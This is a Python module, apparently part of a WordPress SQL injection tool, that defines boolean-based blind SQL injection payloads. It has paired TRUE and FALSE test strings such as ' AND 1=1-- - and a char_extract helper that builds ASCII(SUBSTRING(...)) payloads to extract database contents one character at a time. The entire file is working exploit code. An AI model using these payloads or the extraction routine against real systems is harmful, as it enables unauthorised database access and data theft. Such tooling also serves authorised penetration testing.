"""Boolean-based blind payloads. Compare TRUE vs FALSE response signatures."""
from wpsqli.payloads.base import BasePayloadFactory, Payload, PayloadSet


class BooleanPayloads(BasePayloadFactory):
    technique = "boolean"

    TRUE_TESTS = [
        "' AND 1=1-- -",
        "' AND '1'='1",
        "\" AND 1=1-- -",
        ") AND 1=1-- -",
        " AND 1=1",
    ]
    FALSE_TESTS = [
        "' AND 1=2-- -",
        "' AND '1'='2",
        "\" AND 1=2-- -",
        ") AND 1=2-- -",
        " AND 1=2",
    ]

    def build(self, **_):
        ps = PayloadSet(technique="boolean")
        for t, f in zip(self.TRUE_TESTS, self.FALSE_TESTS):
            ps.items.append(Payload(raw=t, technique="boolean", description="TRUE branch"))
            ps.items.append(Payload(raw=f, technique="boolean", description="FALSE branch"))
        return ps

    @staticmethod
    def char_extract(query: str, position: int, ascii_value: int):
        """Build a boolean payload that asks: is char N of (query) == ascii_value?"""
        return f"' AND ASCII(SUBSTRING(({query}),{position},1))={ascii_value}-- -"
